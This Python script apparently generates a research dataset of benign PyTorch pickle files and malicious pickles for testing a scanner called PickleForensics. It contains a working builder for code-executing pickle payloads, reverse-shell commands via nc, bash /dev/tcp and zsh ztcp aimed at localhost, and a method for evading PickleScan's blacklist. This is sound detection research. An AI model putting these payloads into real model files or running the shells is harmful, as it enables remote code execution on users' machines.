"""
═══════════════════════════════════════════════════════════════════
PICKLEFORENSICS  —  STEP 1: Dataset Generation
═══════════════════════════════════════════════════════════════════

WHAT THIS DOES
--------------
Generates two groups of files that simulate what you would find
on a Model Hub like Hugging Face:

  GROUP A — BENIGN  (100 files)
    Real PyTorch model objects saved with torch.save().
    These represent legitimate models: nn.Linear, nn.Embedding,
    small MLPs, state dictionaries. They use ONLY standard Python
    and PyTorch modules during deserialization.

  GROUP B — MALICIOUS  (120 files across 6 attack types, 20 each)
    Standalone pickle payloads. Each file is a hand-crafted pickle
    that imports a Python function and calls it — executing code
    during deserialization. We use 6 different attack types to
    test which detectors can catch which attacks.

HOW PICKLE ATTACKS WORK
------------------------
A pickle file is a sequence of stack-machine instructions (opcodes).
The attacker abuses three opcodes:

  GLOBAL  module  name   →  imports module.name onto the stack
  BINUNICODE  "arg"      →  pushes a string argument
  REDUCE                 →  calls the function with that argument

So the payload:   GLOBAL builtins eval  +  BINUNICODE "exec('...')"  +  REDUCE
is equivalent to: builtins.eval("exec('...')") being called at load time.

Every attack type (A1–A6) uses exactly this same three-opcode skeleton.
The ONLY difference between a PickleScan-detectable attack and a
PickleScan-evading attack is the MODULE NAME in the GLOBAL opcode.

  A1, A2, A3  →  use 'builtins' or 'os' which are on PickleScan's blacklist
  A4, A5, A6  →  use 'execute', 'raft', 'slutterprime' which are NOT

This is exactly the gap demonstrated in DynaHug Table 2.

WHY THIS MATTERS FOR PICKLEFORENSICS
--------------------------------------
PickleForensics does NOT look at the module name. Instead it looks at
the STRUCTURAL PATTERN: did a GLOBAL call import from a NON-STANDARD
namespace? Did a REDUCE immediately follow? This catches ALL 6 attack
types regardless of which module name is used.
"""

import os, struct, random, shutil
import numpy as np
import torch
import torch.nn as nn

random.seed(42)
np.random.seed(42)

BENIGN_DIR = "data/benign"
MAL_DIR    = "data/malicious"


# ─────────────────────────────────────────────────────────────────────
# BENIGN MODEL GENERATORS
# These produce real PyTorch pickle files with standard-library imports
# ─────────────────────────────────────────────────────────────────────

def make_linear():
    """A simple linear layer — most common model component on HF."""
    return nn.Linear(random.randint(64, 512), random.randint(64, 512))

def make_embedding():
    """Embedding layer — used in NLP models for word vectors."""
    return nn.Embedding(random.randint(500, 10000), random.choice([64,128,256,512]))

def make_mlp():
    """Small multi-layer perceptron — basic classifier architecture."""
    sizes = [random.randint(64, 256) for _ in range(random.randint(3, 5))]
    layers = []
    for i in range(len(sizes) - 1):
        layers.append(nn.Linear(sizes[i], sizes[i+1]))
        layers.append(nn.ReLU())
    return nn.Sequential(*layers[:-1])

def make_state_dict():
    """Model state dictionary — how HF stores model weights."""
    model = make_linear()
    return {
        "model_state_dict": model.state_dict(),
        "config": {
            "hidden_size": random.choice([256, 512, 768]),
            "num_layers":  random.randint(2, 12),
            "task":        random.choice(["text-generation","text-classification"]),
        }
    }

def make_tensor_dict():
    """Raw tensor dictionary — also common in saved HF models."""
    vocab = random.randint(100, 5000)
    dim   = random.choice([64, 128, 256])
    return {
        "embeddings.weight":    torch.randn(vocab, dim),
        "classifier.weight":    torch.randn(random.randint(2,10), dim),
        "classifier.bias":      torch.randn(random.randint(2,10)),
    }

BENIGN_GENERATORS = [make_linear, make_embedding, make_mlp,
                     make_state_dict, make_tensor_dict]


# ─────────────────────────────────────────────────────────────────────
# MALICIOUS PAYLOAD BUILDER
# ─────────────────────────────────────────────────────────────────────

def build_pickle_payload(module: str, function: str, argument: str) -> bytes:
    """
    Constructs a minimal malicious pickle file from raw bytecode.

    The resulting file, when loaded with pickle.loads() or torch.load(),
    will call:   module.function(argument)

    Pickle opcodes used:
      \\x80\\x02        PROTO 2       — declare protocol version
      c<mod>\\n<fn>\\n  GLOBAL        — push module.function onto stack
      q\\x00           BINPUT 0      — memo the function (bookkeeping)
      X<len><str>     BINUNICODE    — push argument string onto stack
      q\\x01           BINPUT 1      — memo the argument
      \\x85            TUPLE1        — wrap argument in a 1-tuple
      q\\x02           BINPUT 2      — memo the tuple
      R               REDUCE        — CALL: function(*tuple) → EXECUTES PAYLOAD
      q\\x03           BINPUT 3      — memo the result
      .               STOP          — end of pickle stream
    """
    arg_bytes = argument.encode("utf-8")
    payload = b""
    payload += b"\x80\x02"                                    # PROTO 2
    payload += b"c" + module.encode() + b"\n"                 # GLOBAL module
    payload += function.encode() + b"\n"                      # GLOBAL function name
    payload += b"q\x00"                                       # BINPUT 0
    payload += b"X" + struct.pack("<I", len(arg_bytes))       # BINUNICODE length
    payload += arg_bytes                                       # BINUNICODE data
    payload += b"q\x01"                                       # BINPUT 1
    payload += b"\x85"                                        # TUPLE1
    payload += b"q\x02"                                       # BINPUT 2
    payload += b"R"                                           # REDUCE ← payload fires here
    payload += b"q\x03"                                       # BINPUT 3
    payload += b"."                                           # STOP
    return payload


# ─────────────────────────────────────────────────────────────────────
# ATTACK TYPE DEFINITIONS
# ─────────────────────────────────────────────────────────────────────
#
# Format: attack_id → (module, function, argument, description, picklescan_blocks)
#
# picklescan_blocks = True means PickleScan's blacklist catches this
# picklescan_blocks = False means PickleScan MISSES this (novel namespace)
#

ATTACK_TYPES = {
    "A1_eval": (
        "builtins", "eval",
        "exec(open('/tmp/pf_A1','w').write('A1_pwned') or '')",
        "Classic eval() — listed in PickleScan's _unsafe_globals",
        True   # PickleScan detects this
    ),
    "A2_staged": (
        "builtins", "eval",
        "exec('''\nimport urllib.request\nopen('/tmp/pf_A2','w').write('staged')\n''')",
        "Staged payload via urllib — Sour Pickles §3 technique",
        True   # PickleScan detects this (still uses builtins.eval)
    ),
    "A3_os_system": (
        "os", "system",
        "touch /tmp/pf_A3",
        "Direct os.system() shell execution — in PickleScan blacklist",
        True   # PickleScan detects this
    ),
    "A4_pypi_execute": (
        "execute", "both",
        "nc -e /bin/sh 127.0.0.1 4444",
        "PyPI 'execute' library — NOT in PickleScan blacklist (DynaHug Table 2)",
        False  # PickleScan MISSES this
    ),
    "A5_raft_revshell": (
        "raft", "run",
        "zsh -c 'ztcp 127.0.0.1 4444 && zsh >&$REPLY 2>&$REPLY'",
        "PyPI 'raft' library reverse shell — NOT in PickleScan blacklist",
        False  # PickleScan MISSES this
    ),
    "A6_slutterprime": (
        "slutterprime", "exec_cmd",
        "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1",
        "Advanced evasion payload — DynaHug §9.6, NOT in PickleScan blacklist",
        False  # PickleScan MISSES this
    ),
}


# ─────────────────────────────────────────────────────────────────────
# MAIN GENERATION FUNCTIONS
# ─────────────────────────────────────────────────────────────────────

def generate_benign(n: int = 100) -> list:
    os.makedirs(BENIGN_DIR, exist_ok=True)
    paths = []
    for i in range(n):
        gen  = BENIGN_GENERATORS[i % len(BENIGN_GENERATORS)]
        obj  = gen()
        path = os.path.join(BENIGN_DIR, f"benign_{i:04d}.pkl")
        torch.save(obj, path)
        paths.append(path)
    return paths


def generate_malicious(n_per_attack: int = 20) -> list:
    import json
    os.makedirs(MAL_DIR, exist_ok=True)
    meta = []
    for attack_id, (module, fn, arg, desc, ps_blocks) in ATTACK_TYPES.items():
        for i in range(n_per_attack):
            path    = os.path.join(MAL_DIR, f"mal_{attack_id}_{i:03d}.pkl")
            payload = build_pickle_payload(module, fn, arg)
            with open(path, "wb") as f:
                f.write(payload)
            meta.append({
                "path": path, "attack_id": attack_id,
                "module": module, "function": fn,
                "desc": desc, "picklescan_blocks": ps_blocks
            })
    with open("data/malicious_meta.json", "w") as f:
        json.dump(meta, f, indent=2)
    return meta


if __name__ == "__main__":
    print("─" * 60)
    print("STEP 1: Generating Dataset")
    print("─" * 60)

    # Clean slate
    for d in [BENIGN_DIR, MAL_DIR, "data/repaired"]:
        shutil.rmtree(d, ignore_errors=True)
        os.makedirs(d, exist_ok=True)

    benign = generate_benign(100)
    mal    = generate_malicious(20)

    print(f"\n  Benign files : {len(benign):>4}  (real PyTorch models)")
    print(f"  Malicious    : {len(mal):>4}  (6 attack types × 20 files)")
    print(f"  Total dataset: {len(benign)+len(mal):>4}\n")

    print("  Attack type breakdown:")
    print(f"  {'ID':<22} {'Detectable by PickleScan':<26} {'Description'}")
    print(f"  {'─'*22} {'─'*26} {'─'*40}")
    for aid, (mod, fn, arg, desc, blocks) in ATTACK_TYPES.items():
        tag = "✓  YES (blacklisted)" if blocks else "✗  NO  (novel namespace)"
        print(f"  {aid:<22} {tag:<26} {desc}")

    print(f"\n  Key insight:")
    print(f"  A1/A2/A3 use 'builtins'/'os' — these ARE on PickleScan's blacklist")
    print(f"  A4/A5/A6 use 'execute'/'raft'/'slutterprime' — NOT on the list")
    print(f"  PickleForensics catches ALL 6 by checking the STRUCTURE,")
    print(f"  not the specific module name.\n")
